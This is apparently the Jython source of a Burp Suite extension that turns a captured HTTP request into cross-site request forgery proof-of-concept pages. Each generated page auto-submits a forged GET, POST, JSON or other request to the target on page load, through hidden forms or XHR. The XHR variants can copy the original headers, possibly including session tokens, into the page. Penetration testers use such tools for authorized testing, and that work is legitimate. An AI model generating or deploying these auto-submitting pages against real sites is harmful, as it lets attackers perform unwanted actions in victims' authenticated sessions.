from burp import IBurpExtender, IContextMenuFactory
from javax.swing import JMenuItem, JOptionPane, JDialog, JTextArea, JScrollPane, JButton, JPanel, JFrame
from java.awt import Toolkit, BorderLayout
from java.awt.datatransfer import StringSelection
from java.util import ArrayList
import traceback

class BurpExtender(IBurpExtender, IContextMenuFactory):
    
    def registerExtenderCallbacks(self, callbacks):
        self._callbacks = callbacks
        self._helpers = callbacks.getHelpers()
        
        callbacks.setExtensionName("CSRF PoC Generator")
        callbacks.registerContextMenuFactory(self)
        
        print("[+] CSRF PoC Generator loaded successfully!")
        print("[+] Right-click any request and select 'Generate CSRF PoC'")
    
    def createMenuItems(self, invocation):
        menu = ArrayList()
        menu.add(JMenuItem("Generate CSRF PoC (With Headers)", 
                          actionPerformed=lambda x: self.generate_csrf_poc_wrapper(invocation, True)))
        menu.add(JMenuItem("Generate CSRF PoC (Without Headers)", 
                          actionPerformed=lambda x: self.generate_csrf_poc_wrapper(invocation, False)))
        return menu
    
    def generate_csrf_poc_wrapper(self, invocation, include_headers):
        try:
            self.generate_csrf_poc(invocation, include_headers)
        except Exception as e:
            print("[-] Error generating CSRF PoC:")
            print(traceback.format_exc())
            JOptionPane.showMessageDialog(None, 
                "Error: " + str(e) + "\n\nCheck Burp console for details.", 
                "Error", 
                JOptionPane.ERROR_MESSAGE)
    
    def generate_csrf_poc(self, invocation, include_headers):
        messages = invocation.getSelectedMessages()
        
        if len(messages) == 0:
            JOptionPane.showMessageDialog(None, "Please select a request!", "Error", JOptionPane.ERROR_MESSAGE)
            return
        
        print("[*] Generating CSRF PoC...")
        
        # Get the first selected message
        message = messages[0]
        request = message.getRequest()
        http_service = message.getHttpService()
        
        # Analyze request with HTTP service to get full URL
        request_info = self._helpers.analyzeRequest(http_service, request)
        
        # Extract request details
        method = request_info.getMethod()
        headers = request_info.getHeaders()
        
        # Build URL manually from HTTP service and request info
        protocol = http_service.getProtocol()
        host = http_service.getHost()
        port = http_service.getPort()
        
        # Get the path from the first header line (e.g., "GET /path HTTP/1.1")
        request_line = headers[0]
        path = request_line.split(" ")[1] if len(request_line.split(" ")) > 1 else "/"
        
        # Construct full URL
        if (protocol == "https" and port == 443) or (protocol == "http" and port == 80):
            url = "{}://{}{}".format(protocol, host, path)
        else:
            url = "{}://{}:{}{}".format(protocol, host, port, path)
        
        body_offset = request_info.getBodyOffset()
        body_bytes = request[body_offset:]
        body = self._helpers.bytesToString(body_bytes)
        
        print("[*] Method: " + method)
        print("[*] URL: " + url)
        
        # Generate appropriate PoC based on method
        if method == "GET":
            html = self.generate_get_poc(url, include_headers, headers)
        elif method == "POST":
            content_type = self.get_header_value(headers, "Content-Type")
            if "application/json" in content_type:
                html = self.generate_json_poc(url, body, include_headers, headers)
            elif "multipart/form-data" in content_type:
                html = self.generate_multipart_poc(url, body, include_headers, headers)
            else:
                # Regular form POST
                html = self.generate_post_poc(url, body, include_headers, headers)
        else:
            html = self.generate_xhr_poc(url, method, body, include_headers, headers)
        
        print("[*] PoC generated, showing dialog...")
        
        # Show the PoC in a dialog
        self.show_poc_dialog(html, include_headers)
    
    def show_poc_dialog(self, html, include_headers):
        try:
            # Create dialog
            dialog = JDialog()
            dialog.setTitle("CSRF PoC - " + ("With Headers" if include_headers else "Without Headers"))
            dialog.setSize(800, 600)
            dialog.setLocationRelativeTo(None)
            dialog.setModal(False)
            
            # Create text area with the HTML
            text_area = JTextArea(html)
            text_area.setEditable(False)
            text_area.setLineWrap(True)
            text_area.setWrapStyleWord(True)
            text_area.setCaretPosition(0)
            
            # Add scroll pane
            scroll_pane = JScrollPane(text_area)
            
            # Create button panel
            button_panel = JPanel()
            
            # Copy to clipboard button
            def copy_action(e):
                try:
                    clipboard = Toolkit.getDefaultToolkit().getSystemClipboard()
                    clipboard.setContents(StringSelection(html), None)
                    JOptionPane.showMessageDialog(
                        dialog,
                        "CSRF PoC copied to clipboard!",
                        "Success",
                        JOptionPane.INFORMATION_MESSAGE
                    )
                except Exception as ex:
                    print("[-] Copy error: " + str(ex))
            
            copy_button = JButton("Copy to Clipboard")
            copy_button.addActionListener(copy_action)
            
            # Close button
            close_button = JButton("Close")
            close_button.addActionListener(lambda e: dialog.dispose())
            
            button_panel.add(copy_button)
            button_panel.add(close_button)
            
            # Layout
            dialog.getContentPane().setLayout(BorderLayout())
            dialog.getContentPane().add(scroll_pane, BorderLayout.CENTER)
            dialog.getContentPane().add(button_panel, BorderLayout.SOUTH)
            
            # Show dialog
            dialog.setVisible(True)
            print("[+] Dialog displayed successfully")
            
        except Exception as e:
            print("[-] Error showing dialog:")
            print(traceback.format_exc())
            raise
    
    def generate_get_poc(self, url, include_headers, headers):
        if include_headers:
            # For GET with headers, use XHR instead of form
            header_list = self.generate_xhr_headers(headers)
            html = """<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC - GET Request (with headers)</title>
</head>
<body>
    <h1>CSRF PoC - GET Request (with headers)</h1>
    <p>This page will automatically submit the request...</p>
    
    <script>
        function sendRequest() {{
            var xhr = new XMLHttpRequest();
            xhr.open("GET", "{url}", true);
{headers}
            
            xhr.onreadystatechange = function() {{
                if (xhr.readyState === 4) {{
                    document.getElementById('result').innerHTML = 
                        '<strong>Response:</strong><br>' + 
                        '<pre>' + xhr.responseText + '</pre>';
                }}
            }};
            
            xhr.send();
        }}
        
        // Auto-submit on page load
        window.onload = function() {{
            sendRequest();
        }};
    </script>
    
    <button onclick="sendRequest()">Send Request</button>
    <div id="result"></div>
</body>
</html>""".format(url=url, headers=header_list)
        else:
            html = """<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC - GET Request</title>
</head>
<body>
    <h1>CSRF PoC - GET Request</h1>
    <p>This page will automatically submit the request...</p>
    
    <script>
        // Auto-submit on page load
        window.onload = function() {{
            document.getElementById('csrfForm').submit();
        }};
    </script>
    
    <form id="csrfForm" action="{url}" method="GET">
        <input type="submit" value="Submit Request">
    </form>
</body>
</html>""".format(url=url)
        
        return html
    
    def generate_post_poc(self, url, body, include_headers, headers):
        if include_headers:
            # For POST with headers, use XHR
            header_list = self.generate_xhr_headers(headers)
            params = self.parse_body_params(body)
            body_data = "&".join(["{}={}".format(self.js_escape(k), self.js_escape(v)) for k, v in params.items()])
            
            html = """<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC - POST Request (with headers)</title>
</head>
<body>
    <h1>CSRF PoC - POST Request (with headers)</h1>
    <p>This page will automatically submit the request...</p>
    
    <script>
        function sendRequest() {{
            var xhr = new XMLHttpRequest();
            xhr.open("POST", "{url}", true);
            xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
{headers}
            
            xhr.onreadystatechange = function() {{
                if (xhr.readyState === 4) {{
                    document.getElementById('result').innerHTML = 
                        '<strong>Response:</strong><br>' + 
                        '<pre>' + xhr.responseText + '</pre>';
                }}
            }};
            
            xhr.send("{body_data}");
        }}
        
        // Auto-submit on page load
        window.onload = function() {{
            sendRequest();
        }};
    </script>
    
    <button onclick="sendRequest()">Send Request</button>
    <div id="result"></div>
</body>
</html>""".format(url=url, headers=header_list, body_data=body_data)
        else:
            # Parse form parameters
            params = self.parse_body_params(body)
            form_fields = ""
            
            for key, value in params.items():
                form_fields += '        <input type="hidden" name="{}" value="{}">\n'.format(
                    self.html_escape(key), self.html_escape(value))
            
            html = """<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC - POST Request</title>
</head>
<body>
    <h1>CSRF PoC - POST Request</h1>
    <p>This page will automatically submit the request...</p>
    
    <script>
        // Auto-submit on page load
        window.onload = function() {{
            document.getElementById('csrfForm').submit();
        }};
    </script>
    
    <form id="csrfForm" action="{url}" method="POST">
{form_fields}
        <input type="submit" value="Submit Request">
    </form>
</body>
</html>""".format(url=url, form_fields=form_fields)
        
        return html
    
    def generate_json_poc(self, url, body, include_headers, headers):
        header_list = ""
        if include_headers:
            header_list = self.generate_xhr_headers(headers)
        
        html = """<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC - JSON Request</title>
</head>
<body>
    <h1>CSRF PoC - JSON Request</h1>
    <p>This page will automatically submit the JSON request...</p>
    
    <script>
        function sendRequest() {{
            var xhr = new XMLHttpRequest();
            xhr.open("POST", "{url}", true);
            xhr.setRequestHeader("Content-Type", "application/json");
{headers}
            
            var data = {body};
            
            xhr.onreadystatechange = function() {{
                if (xhr.readyState === 4) {{
                    document.getElementById('result').innerHTML = 
                        '<strong>Response:</strong><br>' + 
                        '<pre>' + xhr.responseText + '</pre>';
                }}
            }};
            
            xhr.send(JSON.stringify(data));
        }}
        
        // Auto-submit on page load
        window.onload = function() {{
            sendRequest();
        }};
    </script>
    
    <button onclick="sendRequest()">Send Request</button>
    <div id="result"></div>
</body>
</html>""".format(url=url, body=body if body else '{}', headers=header_list)
        
        return html
    
    def generate_multipart_poc(self, url, body, include_headers, headers):
        # For multipart, we'll use a simpler approach
        html = """<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC - Multipart Request</title>
</head>
<body>
    <h1>CSRF PoC - Multipart Request</h1>
    <p>Note: For multipart/form-data with files, manual modification may be needed.</p>
    
    <form id="csrfForm" action="{url}" method="POST" enctype="multipart/form-data">
        <!-- Add your form fields here -->
        <input type="text" name="field1" value="value1">
        <input type="file" name="file">
        <input type="submit" value="Submit Request">
    </form>
    
    <script>
        // Auto-submit on page load (optional)
        // window.onload = function() {{
        //     document.getElementById('csrfForm').submit();
        // }};
    </script>
</body>
</html>""".format(url=url)
        
        return html
    
    def generate_xhr_poc(self, url, method, body, include_headers, headers):
        header_list = ""
        if include_headers:
            header_list = self.generate_xhr_headers(headers)
        
        html = """<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC - {method} Request</title>
</head>
<body>
    <h1>CSRF PoC - {method} Request</h1>
    <p>This page will automatically submit the request...</p>
    
    <script>
        function sendRequest() {{
            var xhr = new XMLHttpRequest();
            xhr.open("{method}", "{url}", true);
{headers}
            
            xhr.onreadystatechange = function() {{
                if (xhr.readyState === 4) {{
                    document.getElementById('result').innerHTML = 
                        '<strong>Response:</strong><br>' + 
                        '<pre>' + xhr.responseText + '</pre>';
                }}
            }};
            
            xhr.send({body});
        }}
        
        // Auto-submit on page load
        window.onload = function() {{
            sendRequest();
        }};
    </script>
    
    <button onclick="sendRequest()">Send Request</button>
    <div id="result"></div>
</body>
</html>""".format(method=method, url=url, body='"{}"'.format(body) if body else 'null', headers=header_list)
        
        return html
    
    def generate_xhr_headers(self, headers):
        """Generate XHR setRequestHeader calls for all relevant headers"""
        header_list = ""
        for header in headers[1:]:  # Skip first line (request line)
            if ":" in header:
                key, value = header.split(":", 1)
                key = key.strip()
                value = value.strip()
                # Skip certain headers that can't be set or cause issues
                if key.lower() not in ["host", "content-length", "connection", "user-agent", "accept-encoding", "origin", "referer"]:
                    header_list += '            xhr.setRequestHeader("{}", "{}");\n'.format(
                        self.js_escape(key), self.js_escape(value))
        return header_list
    
    def generate_header_script(self, headers):
        script = "// Note: Custom headers may require CORS and might not work in simple forms\n"
        script += "        // These headers are documented for reference:\n"
        for header in headers[1:]:
            if ":" in header:
                script += "        // " + header + "\n"
        return script
    
    def parse_body_params(self, body):
        params = {}
        if not body:
            return params
        
        try:
            pairs = body.split("&")
            for pair in pairs:
                if "=" in pair:
                    key, value = pair.split("=", 1)
                    # URL decode
                    key = self._helpers.urlDecode(key)
                    value = self._helpers.urlDecode(value)
                    params[key] = value
        except Exception as e:
            print("[-] Error parsing body params: " + str(e))
        
        return params
    
    def get_header_value(self, headers, header_name):
        for header in headers:
            if ":" in header:
                key, value = header.split(":", 1)
                if key.strip().lower() == header_name.lower():
                    return value.strip()
        return ""
    
    def html_escape(self, text):
        return text.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace('"', "&quot;").replace("'", "&#x27;")
    
    def js_escape(self, text):
        return text.replace("\\", "\\\\").replace('"', '\\"').replace("'", "\\'").replace("\n", "\\n").replace("\r", "\\r")
